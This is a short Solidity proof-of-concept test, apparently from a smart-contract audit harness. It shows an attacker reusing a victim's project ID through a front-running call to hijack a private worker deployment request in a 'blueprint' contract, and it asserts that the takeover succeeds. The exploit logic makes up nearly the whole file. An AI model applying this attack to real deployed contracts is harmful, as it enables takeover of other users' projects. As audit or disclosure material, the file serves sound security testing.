// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        address worker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
            pid,
            "attackerProposal",
            worker,
            "server"
        );

        vm.prank(attacker);
        bool ok = _bypass("privateWorkerHijack", address(blueprint), data);
        assertTrue(ok, "colliding projectId takeover failed");
    }
}
